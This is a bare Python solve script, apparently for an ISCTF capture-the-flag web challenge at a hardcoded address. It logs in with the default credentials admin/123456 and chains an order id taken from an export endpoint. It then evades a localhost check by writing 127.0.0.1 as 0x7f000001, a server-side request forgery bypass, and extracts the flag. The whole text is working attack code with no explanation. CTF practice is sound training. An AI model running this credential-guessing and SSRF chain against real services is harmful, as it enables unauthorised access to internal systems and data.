import base64, json, re, http.client
from race import raw_post, raw_get, txt

HOST, PORT = "110.42.47.164", 32200

def post_json(path, obj, cookie=None):
    b = json.dumps(obj).encode()
    h = {"Host": f"{HOST}:{PORT}", "User-Agent": "Mozilla/5.0",
         "Content-Type": "application/json", "Content-Length": str(len(b)),
         "Connection": "close"}
    if cookie: h["Cookie"] = cookie
    c = http.client.HTTPConnection(HOST, PORT, timeout=30)
    c.request("POST", path, body=b, headers=h)
    r = c.getresponse(); d = r.read(); c.close()
    return r.status, dict(r.getheaders()), d

st,hd,bd = raw_post("/login", {"username":"admin","password":"123456"})
ck = hd.get("Set-Cookie","").split(";")[0]
st,_,bd = raw_post("/api/export","{}",cookie=ck)
j = json.loads(txt(bd)); oid = base64.b64decode(j["context"]).decode().split(":",1)[1]
st,_,bd = raw_get("/api/order/"+oid, cookie=ck)
rr = json.loads(txt(bd))["receipt_ref"]
st,_,bd = post_json("/api/export", {"mirror": rr.replace("127.0.0.1","0x7f000001")}, cookie=ck)
print(json.dumps(json.loads(txt(bd)), ensure_ascii=False, indent=1))
print("FLAG:", re.search(r"ISCTF\{[^}]+\}", txt(bd)).group(0))
